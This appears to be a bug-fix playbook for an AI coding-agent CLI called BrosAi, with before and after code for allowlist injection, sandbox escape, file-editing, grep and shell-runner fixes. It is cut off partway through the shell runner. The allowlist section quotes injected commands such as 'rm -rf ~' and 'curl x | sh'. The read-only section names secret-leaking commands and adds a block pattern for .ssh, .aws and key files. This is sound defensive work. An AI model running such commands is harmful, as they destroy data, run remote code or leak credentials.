# BrosAi fix playbook - problems and solution code

Every code block below is copied from the real source files: **Before** from the original (or your merged) version, **Fix** from the fixed tree.

- `bash check.sh` (from anywhere) shows which fixes are present.
- `bash run-tests.sh` proves they work (Node >= 22.18). Test files are in `tests/`; each takes `SRC=<repo>/src` and defaults to this repo.

---

## 1. Allowlist command injection

**Files:** `src/allow.ts`

**Problem.** An allowlist pattern such as `npm test*` also auto-approved `npm test; rm -rf ~`, `npm test && curl x | sh` or `npm test $(whoami)`.

**Why.** `*` was turned into `.*` and the result matched the whole command string. Only `isReadOnlyCommand` rejected shell metacharacters; `isAllowlisted` did not.

**Before (buggy):**

```ts
function patternToRegex(pattern: string): RegExp {
  const escaped = pattern.replace(/[.+?^${}()|[\]\\]/g, "\\$&").replace(/\*/g, ".*").replace(/\?/g, ".");
  return new RegExp(`^${escaped}$`);
}
```
```ts
export function isAllowlisted(cmd: string): boolean {
  return allowedCommands().some((p) => patternToRegex(p).test(cmd.trim()));
}
```

**Fix:**

```ts
/** Shell metacharacters that let one approved prefix smuggle in a second command. */
const SHELL_META = /[;&|`<>\n\r]|\$\(|\$\{/;

export function isAllowlisted(cmd: string): boolean {
  // An allowlist pattern like "npm test*" must never approve "npm test; rm -rf ~".
  if (SHELL_META.test(cmd)) return false;
  return allowedCommands().some((p) => patternToRegex(p).test(cmd.trim()));
}
```

**Verify:** `tests/bugfix.test.ts` (`allow: blocks injection ;`, `$()`, `&&`).

---

## 2. Allowlist `?` wildcard never worked

**Files:** `src/allow.ts`

**Problem.** `make ?` should match `make a` but matched only a literal dot.

**Why.** The escape step turned `?` into `\?` and the following `.replace(/\?/g, ".")` then rewrote the `?` inside `\?`, leaving `\.`. Order of operations: escape *everything first* (including `*` and `?`), then convert the escaped wildcards back.

**Before (buggy):**

```ts
function patternToRegex(pattern: string): RegExp {
  const escaped = pattern.replace(/[.+?^${}()|[\]\\]/g, "\\$&").replace(/\*/g, ".*").replace(/\?/g, ".");
  return new RegExp(`^${escaped}$`);
}
```

**Fix:**

```ts
function patternToRegex(pattern: string): RegExp {
  // escape every regex metachar (including * and ?), then turn the escaped wildcards back into regex
  const escaped = pattern
    .replace(/[.+^${}()|[\]\\*?]/g, "\\$&")
    .replace(/\\\*/g, ".*")
    .replace(/\\\?/g, ".");
  return new RegExp(`^${escaped}$`);
}
```

**Verify:** `tests/bugfix.test.ts` (`allow: ? matches 1 char`, `? not literal-dot`).

---

## 3. `edit_file` corrupts text containing `$`, and fails on CRLF files

**Files:** `src/tools/index.ts`

**Problem.** Replacing with new code that contains `$&`, `$'`, `$1` (shell, regex, JS template strings) wrote garbage. Files with Windows line endings could not be edited because the model sends LF-only text.

**Why.** `String.prototype.replace(str, str)` interprets `$` patterns in the replacement. `split(old).length` also allocates a copy of the file per call.

**Before (buggy):**

```ts
    async execute(args: any, ctx: ToolContext): Promise<ToolResult> {
      const p = safePath(ctx, args.path);
      if (!existsSync(p)) return { ok: false, output: `File not found: ${args.path}` };
      const content = readFileSync(p, "utf8");
      const count = content.split(args.old_string).length - 1;
      if (count === 0) return { ok: false, output: "old_string not found in file" };
      if (count > 1) return { ok: false, output: `old_string appears ${count} times; provide more context` };
      const tmp = `${p}.tmp-${process.pid}`;
      writeFileSync(tmp, content.replace(args.old_string, args.new_string), "utf8");
      renameSync(tmp, p);
      return { ok: true, output: `Edited ${relative(ctx.cwd, p)}` };
    },
```

**Fix:**

```ts
      const content = readFileSync(p, "utf8");
      let oldS: string = args.old_string, newS: string = args.new_string;
      // CRLF files: the model sees/produces LF-only text, so match and write in the file's own line endings
      if (content.includes("\r\n") && !oldS.includes("\r\n") && oldS.includes("\n")) {
        oldS = oldS.replace(/\n/g, "\r\n"); newS = newS.replace(/\r?\n/g, "\r\n");
      }
      if (!oldS) return { ok: false, output: "old_string must not be empty" };
      const first = content.indexOf(oldS);
      if (first < 0) return { ok: false, output: "old_string not found in file" };
      if (content.indexOf(oldS, first + oldS.length) >= 0) {
        let count = 2, at = content.indexOf(oldS, first + oldS.length);
        while ((at = content.indexOf(oldS, at + oldS.length)) >= 0) count++;
        return { ok: false, output: `old_string appears ${count} times; provide more context` };
      }
      // slice-splice: no regex/replacement-pattern semantics at all
      writeAtomic(p, content.slice(0, first) + newS + content.slice(first + oldS.length));
```

Rule: never feed model/user text to `String.replace` as the replacement; use `indexOf` + `slice` (or a function replacer).

**Verify:** `tests/bugfix.test.ts` (`edit_file literal $ preserved`), `tests/perf.test.ts` (`edit_file matches LF input against CRLF file`).

---

## 4. Ctrl+C mid-turn corrupts the saved conversation

**Files:** `src/agent.ts`

**Problem.** Cancelling while several tool calls were pending left some `tool_call`s without a `tool` message. The next `--continue`/resume failed at the provider with an API error.

**Why.** The loop `break`-ed right after the current tool, so the remaining calls never got a result. Providers require every `tool_call_id` to be answered.

**Before (buggy):**

```ts
    for (const tc of toolCalls) {
      opts.events?.onToolStart?.(tc.name, tc.arguments);
      const result = await runTool(tc.name, tc.arguments, ctx);
      opts.events?.onToolEnd?.(tc.name, result);
      messages.push({ role: "tool", tool_call_id: tc.id, name: tc.name, content: result.output });
      if (opts.signal?.aborted) { cancelled = true; break; }
    }
    if (cancelled) break;
```

**Fix:**

```ts
    let i = 0;
    while (i < toolCalls.length) {
      // Every tool_call must get a tool message, even after Ctrl+C, or the saved history is invalid.
      if (cancelled || opts.signal?.aborted) {
        cancelled = true;
        for (; i < toolCalls.length; i++) {
          const tc = toolCalls[i];
          messages.push({ role: "tool", tool_call_id: tc.id, name: tc.name, content: "Cancelled by user before this tool ran" });
        }
        break;
      }
      let j = i + 1;
      if (parallelSafe(toolCalls[i])) while (j < toolCalls.length && parallelSafe(toolCalls[j])) j++;
      const batch = toolCalls.slice(i, j);
      for (const tc of batch) opts.events?.onToolStart?.(tc.name, tc.arguments);
      const results = batch.length === 1
        ? [await runTool(batch[0].name, batch[0].arguments, ctx)]
        : await Promise.all(batch.map((tc) => runTool(tc.name, tc.arguments, ctx)));
      batch.forEach((tc, k) => {
        opts.events?.onToolEnd?.(tc.name, results[k]);
        messages.push({ role: "tool", tool_call_id: tc.id, name: tc.name, content: results[k].output });
      });
      i = j;
      if (opts.signal?.aborted) cancelled = true;
    }
    if (cancelled) break;
```

**Verify:** `tests/bugfix.test.ts` (`abort: all 3 tool_calls answered`).

---

## 5. Edits drop the executable bit

**Files:** `src/tools/index.ts`

**Problem.** `edit_file`/`write_file`/`apply_patch` on a script removed `+x`.

**Why.** Atomic write = write temp file + rename; the temp file got default permissions, not the original's.

**Before (buggy):**

```ts
    async execute(args: any, ctx: ToolContext): Promise<ToolResult> {
      const p = safePath(ctx, args.path);
      mkdirSync(dirname(p), { recursive: true });
      const tmp = `${p}.tmp-${process.pid}`;
      writeFileSync(tmp, args.content, "utf8");
      renameSync(tmp, p);
      return { ok: true, output: `Wrote ${relative(ctx.cwd, p)} (${args.content.length} bytes)` };
    },
```

**Fix:**

```ts
/** Atomic write that keeps the existing file's permission bits (e.g. the +x on scripts). */
function writeAtomic(p: string, content: string): void {
  let mode = 0o666;
  try { mode = statSync(p).mode & 0o777; } catch {}
  const tmp = `${p}.tmp-${process.pid}`;
  writeFileSync(tmp, content, { encoding: "utf8", mode });
  renameSync(tmp, p);
}
```

All three writers call `writeAtomic(p, content)`.

**Verify:** `tests/bugfix.test.ts` (`edit_file keeps +x`).

---

## 6. Workspace sandbox: symlink escape and `..foo` false positive

**Files:** `src/tools/index.ts`

**Problem.** A symlink inside the workspace pointing at `/etc` let file tools read outside it. Separately, a legitimate file named `..foo.txt` was rejected.

**Why.** The check was lexical (`rel.startsWith("..")`). It must (a) compare path *segments* and (b) compare `realpath`s, resolving the deepest existing ancestor for files that do not exist yet.

**Before (buggy):**

```ts
function safePath(ctx: ToolContext, p: string): string {
  const abs = isAbsolute(p) ? resolve(p) : resolve(ctx.cwd, p);
  const rel = relative(ctx.cwd, abs);
  if (rel.startsWith("..") || isAbsolute(rel)) throw new Error(`Path escapes workspace: ${p}`);
  return abs;
}
```

**Fix:**

```ts
function isInside(base: string, target: string): boolean {
  const rel = relative(base, target);
  return rel === "" || (rel !== ".." && !rel.startsWith(".." + sep) && !isAbsolute(rel));
}

/** Resolve symlinks on the deepest existing ancestor so links can't point out of the workspace. */
function realish(p: string): string {
  let cur = p;
  const tail: string[] = [];
  for (;;) {
    try { return join(realpathSync(cur), ...tail.reverse()); } catch {
      const parent = dirname(cur);
      if (parent === cur) return p;
      tail.push(cur.slice(parent.length).replace(/^[\\/]+/, ""));
      cur = parent;
    }
  }
}

export function safePath(ctx: ToolContext, p: string): string {
  const abs = isAbsolute(p) ? resolve(p) : resolve(ctx.cwd, p);
  if (!isInside(ctx.cwd, abs)) throw new Error(`Path escapes workspace: ${p}`);
  if (!isInside(realish(ctx.cwd), realish(abs))) throw new Error(`Path escapes workspace via symlink: ${p}`);
  return abs;
}
```

**Verify:** `tests/bugfix.test.ts` (`symlink escape blocked`, `'..foo' filename allowed`). Note: `run_command` is NOT sandboxed by this.

---

## 7. "Read-only" auto-approve list was too generous

**Files:** `src/allow.ts`

**Problem.** `printenv`, `cat ~/.brosai/config.json`, `git branch -D x`, `sort -o file`, `git diff --output=file`, `rg --pre=sh` were auto-approved. The first two leak API keys to the model; the rest write files or run programs.

**Why.** First-token matching assumed every flag of an allowed binary is harmless.

**Fix:**

```ts
/** True when the command is a simple read-only invocation with no shell metacharacters. */
export function isReadOnlyCommand(cmd: string): boolean {
  const c = cmd.trim();
  if (!c) return false;
  // reject compound/expansive commands — first-token matching is meaningless otherwise
  if (/[;&|`$<>\\\n]/.test(c) || c.includes("$(")) return false;
  const tokens = c.split(/\s+/);
  const bin = tokens[0].replace(/^.*\//, "");
  if ((bin === "rg" || bin === "grep") && tokens.some((t) => t.startsWith("--pre"))) return false;
  // reading the agent's own config would leak provider API keys to the model
  if (/\.brosai|config\.json|\.env|\.ssh|\.aws|id_rsa/i.test(c)) return false;
  if (SAFE_BINARIES.has(bin)) return true;
  if (bin === "git") {
    const args = tokens.slice(1).filter((t) => !t.startsWith("-"));
    // git global flags like -c key=val or --exec-path can execute arbitrary commands
    if (tokens.slice(1).some((t) => t === "-c" || t.startsWith("--exec") || t === "-C" || t.startsWith("--git-dir") || t.startsWith("--work-tree"))) return false;
    if (tokens.some((t) => t === "--output" || t.startsWith("--output="))) return false;
    return SAFE_GIT_SUBCOMMANDS.has(args[0] ?? "");
  }
  return false;
}
```

Also removed from `SAFE_BINARIES`/`SAFE_GIT_SUBCOMMANDS`: `printenv`, `less`, `more`, `sort`, and `git branch`.

**Verify:** `tests/bugfix.test.ts` (`readonly: printenv no`, `cat config no`, `git branch -D no`, `rg --pre no`).

---

## 8. `install.sh` installed a Linux binary on macOS

**Files:** `install.sh`

**Problem.** On macOS the script downloaded `brosai-linux`, which cannot run.

**Why.** Only a Linux (and Windows) binary is released, but the OS `case` accepted `darwin`.

**Before (buggy):**

```bash
  linux|darwin) ;;
```

**Fix:**

```bash
case "$OS" in
  linux) ;;
  darwin)
    echo "No prebuilt macOS binary is published yet (the release only has a Linux build)." >&2
    echo "Build from source instead: bun build src/cli.ts --compile --outfile brosai" >&2
    exit 1 ;;
  *) echo "Unsupported OS: $OS" >&2; exit 1 ;;
esac
```

**Verify:** `bash -n install.sh`, then run it on a Mac: it must exit 1 with the build-from-source hint. Real fix: publish a macOS asset in `release.sh`.

---

## 9. `glob`/`grep` file discovery: slow, wrong, and blind to dotfolders

**Files:** `src/tools/fast.ts`, `src/tools/index.ts`

**Problem.** `glob "*.ts"` matched nothing (only root files); `.github/**` was invisible; `node_modules` and ignored files were walked on every call; one `statSync` per entry.

**Why.** A hand-written recursive walk with a `startsWith(".")` skip, `statSync` per file, and the glob tested against the full relative path. Use `git ls-files` (accurate `.gitignore`, one process) and fall back to a `readdir`-with-types walk outside git. A glob without `/` matches the basename at any depth (gitignore/ripgrep semantics).

**Before (buggy):**

```ts
    async execute(args: any, ctx: ToolContext): Promise<ToolResult> {
      const results: string[] = [];
      const regex = globToRegex(args.pattern);
      const skip = new Set(["node_modules", ".git", "dist", ".next", "target", ".venv", "__pycache__"]);
      const walk = (dir: string, depth: number) => {
        if (depth > 12 || results.length > 500) return;
        let entries: string[];
        try { entries = readdirSync(dir); } catch { return; }
        for (const name of entries) {
          if (skip.has(name) || name.startsWith(".")) continue;
          const full = join(dir, name);
          try {
            if (statSync(full).isDirectory()) walk(full, depth + 1);
            else if (regex.test(relative(ctx.cwd, full))) results.push(relative(ctx.cwd, full));
          } catch {}
          if (results.length > 500) return;
        }
      };
      walk(ctx.cwd, 0);
      return { ok: true, output: results.length ? results.join("\n") : "No matches" };
    },
```

**Fix:**

```ts
function gitFiles(base: string): Promise<string[] | null> {
  return new Promise((res) => {
    execFile(
      "git",
      ["-C", base, "ls-files", "-z", "--cached", "--others", "--exclude-standard"],
      { maxBuffer: 128 * 1024 * 1024, timeout: 15_000, windowsHide: true },
      (err, out) => res(err ? null : String(out).split("\0").filter(Boolean)),
    );
  });
}
```
```ts
async function walkFiles(base: string, maxFiles: number): Promise<string[]> {
  const out: string[] = [];
  const stack: string[] = [base];
  let n = 0;
  while (stack.length && out.length < maxFiles) {
    const dir = stack.pop()!;
    let ents: Dirent[];
    try { ents = readdirSync(dir, { withFileTypes: true }); } catch { continue; }
    for (const e of ents) {
      if (e.isDirectory()) { if (!SKIP_DIRS.has(e.name)) stack.push(join(dir, e.name)); }
      else if (e.isFile()) out.push(posix(relative(base, join(dir, e.name))));
      if (++n % 4000 === 0) await tick(); // keep Ctrl+C / timers responsive on huge trees
    }
  }
  return out;
}
```
```ts
/** Files under `base`, as paths relative to `cwd` (posix separators), sorted. Includes dotfiles. */
export async function listWorkspaceFiles(cwd: string, base: string, maxFiles = 300_000): Promise<string[]> {
  const rel = (await gitFiles(base)) ?? (await walkFiles(base, maxFiles));
  const prefix = posix(relative(cwd, base));
  const out = prefix ? rel.map((f) => `${prefix}/${f}`) : rel;
  out.sort();
  return out;
}
```
```ts
/** gitignore-style glob rule: a pattern without "/" matches the basename anywhere. */
export function globMatcher(globToRegex: (g: string) => RegExp, pattern: string): (relPath: string) => boolean {
  const re = globToRegex(pattern);
  if (pattern.includes("/")) return (p) => re.test(p);
  return (p) => re.test(p.slice(p.lastIndexOf("/") + 1));
}
```

`glob` tool:

```ts
    async execute(args: any, ctx: ToolContext): Promise<ToolResult> {
      const files = await listWorkspaceFiles(ctx.cwd, ctx.cwd);
      const match = globMatcher(globToRegex, String(args.pattern));
      const hits: string[] = [];
      let total = 0;
      for (const f of files) if (match(f)) { total++; if (hits.length < 500) hits.push(f); }
      if (!total) return { ok: true, output: "No matches" };
      return { ok: true, output: hits.join("\n") + (total > hits.length ? `\n…[${total - hits.length} more matches; narrow the pattern]` : "") };
    },
```

**Verify:** `tests/perf.test.ts` (`glob '*.ts' matches basenames`, `finds dotfolders`, `respects .gitignore`, non-git walk).

---

## 10. `grep` engine: ripgrep when present, safe async fallback otherwise

**Files:** `src/tools/fast.ts`, `src/tools/index.ts`

**Problem.** `grep` read every file fully, split into lines, tested the regex per line, searched binaries, blocked the event loop, and was ~8x slower than needed on a repo with a large `node_modules`.

**Why.** Synchronous full-tree walk + per-line regex. Fix: use `rg` if installed (pattern after `-e`, path after `--`, so a pattern like `--pre=sh` can never be parsed as a flag); otherwise JS with a whole-file multiline prefilter, binary skip (NUL in first 8 KB), size cap, and periodic yields. `rg` exit code 2 (regex syntax it rejects, e.g. lookahead) falls back to JS.

**Before (buggy):**

```ts
    async execute(args: any, ctx: ToolContext): Promise<ToolResult> {
      let re: RegExp;
      try { re = new RegExp(args.pattern); } catch (e) { return { ok: false, output: `Bad regex: ${e}` }; }
      const base = args.path ? safePath(ctx, args.path) : ctx.cwd;
      const globRe = args.glob ? globToRegex(args.glob) : null;
      const skip = new Set(["node_modules", ".git", "dist", ".next", "target"]);
      const hits: string[] = [];
      const walk = (dir: string, depth: number) => {
        if (depth > 12 || hits.length > 300) return;
        let entries: string[];
        try { entries = readdirSync(dir); } catch { return; }
        for (const name of entries) {
          if (skip.has(name)) continue;
          const full = join(dir, name);
          let st;
          try { st = statSync(full); } catch { continue; }
          if (st.isDirectory()) { walk(full, depth + 1); continue; }
          if (globRe && !globRe.test(relative(ctx.cwd, full))) continue;
          if (st.size > 2_000_000) continue;
          let text: string;
          try { text = readFileSync(full, "utf8"); } catch { continue; }
          const lines = text.split("\n");
          for (let i = 0; i < lines.length && hits.length < 300; i++) {
            if (re.test(lines[i])) hits.push(`${relative(ctx.cwd, full)}:${i + 1}: ${lines[i].slice(0, 300)}`);
          }
          if (hits.length > 300) return;
        }
      };
      walk(base, 0);
      return { ok: true, output: clip(hits.length ? hits.join("\n") : "No matches") };
    },
```

**Fix:**

```ts
export function hasRipgrep(): boolean {
  if (process.env.BROSAI_NO_RG === "1") return false;
  if (rgOk === null) {
    try { execFileSync("rg", ["--version"], { stdio: "ignore", timeout: 3000 }); rgOk = true; } catch { rgOk = false; }
  }
  return rgOk;
}
```
```ts
function runRg(o: GrepOptions): Promise<{ code: number; stdout: string; stderr: string }> {
  const args = ["--no-heading", "--line-number", "--color", "never", "--hidden", "--no-require-git", "--max-columns", "300", "--max-columns-preview", "-m", "200"];
  for (const d of [".git", ...SKIP_DIRS]) args.push("-g", `!${d}`);
  if (o.glob) args.push("-g", o.glob);
  if (o.ignoreCase) args.push("-i");
  if (o.filesOnly) args.push("--files-with-matches");
  else if (o.context > 0) args.push("-C", String(Math.min(o.context, 10)));
  args.push("-e", o.pattern, "--", o.target);
  return new Promise((resolve) => {
    const child = spawn("rg", args, { cwd: o.cwd, stdio: ["ignore", "pipe", "pipe"], windowsHide: true });
    let out = "", err = "", killed = false;
    child.stdout.setEncoding("utf8"); child.stderr.setEncoding("utf8");
    child.stdout.on("data", (d: string) => { out += d; if (out.length > 600_000 && !killed) { killed = true; child.kill(); } });
    child.stderr.on("data", (d: string) => { err += d; });
    const to = setTimeout(() => child.kill(), 30_000);
    const ab = () => child.kill();
    o.signal?.addEventListener("abort", ab, { once: true });
    child.on("error", () => { clearTimeout(to); resolve({ code: 2, stdout: out, stderr: "spawn failed" }); });
    child.on("close", (code) => { clearTimeout(to); o.signal?.removeEventListener("abort", ab); resolve({ code: killed ? 0 : (code ?? 2), stdout: out, stderr: err }); });
  });
}
```
```ts
async function jsGrep(o: GrepOptions, files: string[]): Promise<string[]> {
  let re: RegExp, pre: RegExp;
  const flags = o.ignoreCase ? "i" : "";
  re = new RegExp(o.pattern, flags);
  pre = new RegExp(o.pattern, flags + "m"); // whole-file prefilter: rejects non-matching files with one regex call
  const out: string[] = [];
  const ctx = Math.min(o.context, 10);
  let n = 0;
  for (const rel of files) {
    if (out.length >= o.maxResults || o.signal?.aborted) break;
    if (++n % 150 === 0) await tick();
    const abs = join(o.cwd, rel);
    let text: string;
    try {
      const st = statSync(abs);
      if (st.size > 1_500_000 || st.size === 0) continue;
      const buf = readFileSync(abs);
      if (buf.subarray(0, 8000).includes(0)) continue; // binary
      text = buf.toString("utf8");
    } catch { continue; }
    if (!pre.test(text)) continue;
    const lines = text.split("\n");
    const hits: number[] = [];
    for (let i = 0; i < lines.length; i++) if (re.test(lines[i])) { hits.push(i); if (o.filesOnly) break; if (hits.length >= 200) break; }
    if (!hits.length) continue;
    if (o.filesOnly) { out.push(rel); continue; }
    const hitSet = new Set(hits);
    let next = 0, first = true;
    for (const h of hits) {
      const from = Math.max(0, h - ctx), to = Math.min(lines.length - 1, h + ctx);
      if (to < next) continue;
      const start = Math.max(from, next);
      if (ctx && !first && start > next) out.push("--");
      for (let i = start; i <= to; i++) {
        const sepc = hitSet.has(i) ? ":" : "-";
        out.push(`${rel}${sepc}${i + 1}${sepc}${lines[i].slice(0, 300)}`);
      }
      next = to + 1; first = false;
    }
  }
  return out;
}
```
```ts
export async function grepWorkspace(o: GrepOptions, globToRegex: (g: string) => RegExp, abs: string): Promise<string> {
  const cap = (lines: string[]) => {
    const shown = lines.slice(0, o.maxResults);
    return shown.join("\n") + (lines.length > o.maxResults ? `\n…[more results omitted; narrow the pattern, path or glob]` : "");
  };
  if (hasRipgrep()) {
    const r = await runRg(o);
    if (r.code === 0 || r.code === 1) {
      const lines = r.stdout.split("\n").filter((l, i, a) => l !== "" || i < a.length - 1);
      return lines.length && lines[0] !== "" ? cap(lines) : "No matches";
    }
    // exit 2 = e.g. regex syntax rg doesn't support (lookahead, backrefs): fall through to the JS engine
  }
  const files = await listWorkspaceFiles(o.cwd, abs);
  const match = o.glob ? globMatcher(globToRegex, o.glob) : null;
  const lines = await jsGrep(o, match ? files.filter(match) : files);
  return lines.length ? cap(lines) : "No matches";
}
```

`grep` tool (arguments `ignore_case`, `context`, `files_only` added):

```ts
    async execute(args: any, ctx: ToolContext): Promise<ToolResult> {
      try { new RegExp(args.pattern); } catch (e) {
        // JS regex rejected it; ripgrep may still accept it (e.g. (?i) flags), so only fail when rg is unavailable
        if (!(await import("./fast.ts")).hasRipgrep()) return { ok: false, output: `Bad regex: ${e}` };
      }
      const abs = args.path ? safePath(ctx, args.path) : ctx.cwd;
      if (!existsSync(abs)) return { ok: false, output: `Not found: ${args.path}` };
      const target = relative(ctx.cwd, abs) || ".";
      const out = await grepWorkspace({
        pattern: String(args.pattern), cwd: ctx.cwd, target, glob: args.glob ? String(args.glob) : undefined,
        ignoreCase: args.ignore_case === true, context: Math.max(0, Number(args.context) || 0), filesOnly: args.files_only === true,
        maxResults: 300, signal: ctx.signal,
      }, globToRegex, abs);
      return { ok: true, output: clip(out) };
    },
```

**Verify:** `tests/perf.test.ts` (context lines, anchors, lookahead fallback, glob filter, path scope) and `tests/perf-rg.test.ts` (fake `rg`: argument order, exit 1/2 handling).

---

## 11. `read_file` loaded whole files and dumped binaries

**Files:** `src/tools/fast.ts`, `src/tools/index.ts`

**Problem.** A 49 MB log was read fully just to show 20 lines; a binary file produced 30k characters of garbage; huge single lines were returned verbatim.

**Why.** `readFileSync` + `split("\n")` on every call. Fix: read 64 KB chunks, split on byte `0x0A` (never inside a UTF-8 sequence), stop at the requested range, reject files with a NUL in the first 8 KB, cap line length, and tell the model how to continue (`offset=N`).

**Before (buggy):**

```ts
    async execute(args: any, ctx: ToolContext): Promise<ToolResult> {
      const p = safePath(ctx, args.path);
      if (!existsSync(p)) return { ok: false, output: `File not found: ${args.path}` };
      return { ok: true, output: clip(lineSlice(readFileSync(p, "utf8"), args.offset, args.limit)) };
    },
```

**Fix:**

```ts
export function readLineRange(path: string, offset: number, limit: number, maxChars = 30_000, maxLineChars = 2000): LineRange {
  const fd = openSync(path, "r");
  try {
    const size = fstatSync(fd).size;
    const buf = Buffer.allocUnsafe(65536);
    const start = Math.max(1, offset);
    const end = start + Math.max(1, limit);
    const lines: string[] = [];
    let lineNo = 1, chars = 0, carry: Buffer = Buffer.alloc(0), more = false, firstChunk = true, stop = false;

    const take = (b: Buffer, from: number, to: number): boolean => {
      if (lineNo >= start && lineNo < end) {
        let s = b.toString("utf8", from, to);
        if (s.length > maxLineChars) s = s.slice(0, maxLineChars) + "…[line truncated]";
        if (chars + s.length > maxChars && lines.length) { more = true; return false; }
        lines.push(s); chars += s.length + 8;
      }
      lineNo++;
      return lineNo < end;
    };

    for (; !stop;) {
      const n = readSync(fd, buf, 0, buf.length, null);
      if (n === 0) break;
      if (firstChunk) {
        firstChunk = false;
        if (buf.subarray(0, Math.min(n, 8000)).includes(0)) throw new BinaryFileError(`binary file (${size} bytes)`);
      }
      const chunk = carry.length ? Buffer.concat([carry, buf.subarray(0, n)]) : buf.subarray(0, n);
      let from = 0, nl: number;
      while ((nl = chunk.indexOf(10, from)) >= 0) {
        const cont = take(chunk, from, nl);
        from = nl + 1;
        if (!cont) { stop = true; if (!more) more = from < chunk.length || readSync(fd, buf, 0, 1, null) > 0; break; }
      }
      carry = from < chunk.length ? Buffer.from(chunk.subarray(from)) : Buffer.alloc(0);
    }
    if (!stop && carry.length) take(carry, 0, carry.length); // final line without trailing newline
    return { lines, first: start, more, size };
  } finally {
    closeSync(fd);
  }
}
```

`read_file` tool:

```ts
    async execute(args: any, ctx: ToolContext): Promise<ToolResult> {
      const p = safePath(ctx, args.path);
      if (!existsSync(p)) return { ok: false, output: `File not found: ${args.path}` };
      if (statSync(p).isDirectory()) return { ok: false, output: `${args.path} is a directory; use list_dir` };
      try {
        const r = readLineRange(p, Number(args.offset) || 1, Number(args.limit) || 2000);
        if (!r.lines.length) return { ok: true, output: r.size === 0 ? "(empty file)" : `(no lines in range; file has fewer than ${r.first} lines)` };
        const body = r.lines.map((l, i) => `${r.first + i}\t${l}`).join("\n");
        const next = r.first + r.lines.length;
        return { ok: true, output: r.more ? `${body}\n…[more lines available; continue with offset=${next}]` : body };
      } catch (e) {
        if (e instanceof BinaryFileError) return { ok: false, output: `${args.path}: ${e.message}; not read` };
        throw e;
      }
    },
```

**Verify:** `tests/perf.test.ts` (paging, EOF, no trailing newline, empty, binary, multibyte across a chunk boundary).

---

## 12. `run_command`: hangs, orphaned processes, lost output

**Files:** `src/tools/fast.ts`, `src/tools/index.ts`

**Problem.** `cat` (open stdin) and `sleep 30 &` hung until the timeout; a timeout killed only the shell, not its children; Ctrl+C did not stop a running command; >4 MB output hit `maxBuffer` and lost data; a login shell was spawned for every command.

**Why.** `execFile("bash", ["-lc", cmd], { timeout, maxBuffer })`. Fix: `spawn` with `stdio: ["ignore", ...]`, its own process group (`detached`) so the whole tree can be killed (`kill(-pid)`), an `AbortSignal` from the agent, bounded head+tail capture, finish shortly after `exit` even if a background child keeps the pipes open, and the login-shell `PATH` resolved once per session (`BROSAI_LOGIN_SHELL=1` restores per-command login shells).

**Before (buggy):**

```ts
    async execute(args: any, ctx: ToolContext): Promise<ToolResult> {
      if (ctx.approve && !(await ctx.approve(args.command))) return { ok: false, output: "Command denied by user" };
      const timeout = Math.min(args.timeout_ms ?? 120_000, 600_000);
      const isWin = process.platform === "win32";
      const shell = isWin ? "cmd.exe" : "/bin/bash";
      const shellArgs = isWin ? ["/d", "/s", "/c", args.command] : ["-lc", args.command];
      return await new Promise((resolvePromise) => {
        execFile(shell, shellArgs, { cwd: ctx.cwd, timeout, maxBuffer: 4 * 1024 * 1024, windowsHide: true }, (err, stdout, stderr) => {
          const code = err && typeof (err as any).code === "number" ? (err as any).code : err ? 1 : 0;
          resolvePromise({ ok: code === 0, output: clip(`$ ${args.command}\n${stdout ?? ""}${stderr ? "\n[stderr]\n" + stderr : ""}\n[exit ${code}]`) });
        });
      });
    },
```

**Fix:**

```ts
/** Resolve the user's login-shell PATH once (so nvm/pyenv/brew tools still work) instead of paying a login shell per command. */
function getLoginPath(): Promise<string | null> {
  if (process.platform === "win32" || process.env.BROSAI_LOGIN_SHELL === "1") return Promise.resolve(null);
  loginPath ??= new Promise((res) => {
    execFile("/bin/bash", ["-lc", "printf '\\n__BROSAI_PATH__%s__END__' \"$PATH\""], { timeout: 6000, windowsHide: true }, (err, out) => {
      const m = /__BROSAI_PATH__([\s\S]*?)__END__/.exec(String(out));
      res(err || !m ? null : m[1].trim() || null);
    });
  });
  return loginPath;
}
```
```ts
class Capture {
  head = ""; tail = ""; dropped = 0; total = 0;
  headMax: number; tailMax: number;
  constructor(headMax: number, tailMax: number) { this.headMax = headMax; this.tailMax = tailMax; }
  push(s: string) {
    this.total += s.length;
    if (this.head.length < this.headMax) { const room = this.headMax - this.head.length; this.head += s.slice(0, room); s = s.slice(room); }
    if (s) {
      this.tail += s;
      if (this.tail.length > this.tailMax * 2) { const cut = this.tail.length - this.tailMax; this.dropped += cut; this.tail = this.tail.slice(cut); }
    }
  }
  text(): string {
    let tail = this.tail, dropped = this.dropped;
    if (tail.length > this.tailMax) { dropped += tail.length - this.tailMax; tail = tail.slice(-this.tailMax); }
    return dropped ? `${this.head}\n…[${dropped} chars omitted]…\n${tail}` : this.head + tail;
  }
}
```
```ts
export function killTree(child: ChildProcess): void {
  if (!child.pid) return;
  if (process.platform === "win32") { execFile("taskkill", ["/pid", String(child.pid), "/T", "/F"], () => {}); return; }
  try { process.kill(-child.pid, "SIGTERM"); } catch { try { child.kill("SIGTERM"); } catch {} }
  const pid = child.pid;
  setTimeout(() => { try { process.kill(-pid, "SIGKILL"); } catch {} }, 2000).unref();
}
```
```ts
export async function runShell(command: string, cwd: string, timeoutMs: number, signal?: AbortSignal): Promise<ShellResult> {
  const isWin = process.platform === "win32";
  const lp = await getLoginPath();
  const env = { ...process.env };
  if (lp) {
    const have = new Set((process.env.PATH ?? "").split(":"));
    env.PATH = [...lp.split(":"), ...[...have]].filter((p, i, a) => p && a.indexOf(p) === i).join(":");
  }
  const useLogin = process.env.BROSAI_LOGIN_SHELL === "1";
  const shell = isWin ? "cmd.exe" : "/bin/bash";
  const args = isWin ? ["/d", "/s", "/c", command] : [useLogin ? "-lc" : "-c", command];

  return await new Promise<ShellResult>((resolve) => {
    const child = spawn(shell, args, { cwd, env, stdio: ["ignore", "pipe", "pipe"], detached: !isWin, windowsHide: true });
    const out = new Capture(14_000, 14_000), err = new Capture(4_000, 6_000);
    let timedOut = false, cancelled = false, done = false;
    child.stdout!.setEncoding("utf8"); child.stderr!.setEncoding("utf8");
    child.stdout!.on("data", (d: string) => out.push(d));
    child.stderr!.on("data", (d: string) => err.push(d));

    const finish = (code: number) => {
      if (done) return; done = true;
      clearTimeout(timer); signal?.removeEventListener("abort", onAbort);
      child.stdout!.destroy(); child.stderr!.destroy(); // a leftover background process must not hold us hostage
      resolve({ code, stdout: out.text(), stderr: err.text(), timedOut, cancelled });
    };
    const timer = setTimeout(() => { timedOut = true; killTree(child); }, timeoutMs);
    const onAbort = () => { cancelled = true; killTree(child); };
